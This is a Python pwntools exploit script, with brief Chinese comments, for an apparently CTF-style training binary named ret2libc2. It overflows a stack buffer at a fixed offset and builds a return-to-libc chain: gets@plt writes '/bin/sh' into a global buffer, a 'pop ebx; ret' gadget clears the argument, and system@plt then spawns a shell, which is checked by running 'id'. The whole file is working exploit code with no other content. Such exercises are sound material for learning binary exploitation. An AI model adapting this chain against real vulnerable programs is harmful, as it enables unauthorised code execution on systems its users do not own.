#!/usr/bin/env python3
"""ret2libc2：程序里没有 "/bin/sh"，先用 gets 把它写进 buf2，再调 system。

gets 返回后靠 pop ebx;ret 把栈上的 buf2 参数弹掉，堆栈才能对齐到 system。
"""
from pwn import *

context.log_level = "info"
context.arch = "i386"
context.os = "linux"

BIN = "./bin/ret2libc2"
OFFSET = 108

elf = ELF(BIN)
gets_plt = elf.plt["gets"]
system_plt = elf.plt["system"]
buf2 = elf.symbols["buf2"]
pop_ebx = next(elf.search(asm("pop ebx; ret"), executable=True))

log.success("gets@plt = %#x, system@plt = %#x" % (gets_plt, system_plt))
log.success("buf2 = %#x, pop ebx;ret = %#x" % (buf2, pop_ebx))

payload = flat(
    b"A" * OFFSET,
    gets_plt, pop_ebx, buf2,        # gets(buf2)，返回后 pop ebx 弹掉参数
    system_plt, 0xDEADBEEF, buf2,   # system(buf2)
)
log.info("payload = %d bytes" % len(payload))

p = process(BIN)
p.recv(timeout=0.3)
p.sendline(payload)
p.sendline(b"/bin/sh")          # 被 gets 读到 buf2

p.sendline(b"id; echo RET2LIBC2_OK")
print(p.recvall(timeout=2).decode("utf-8", "replace"))
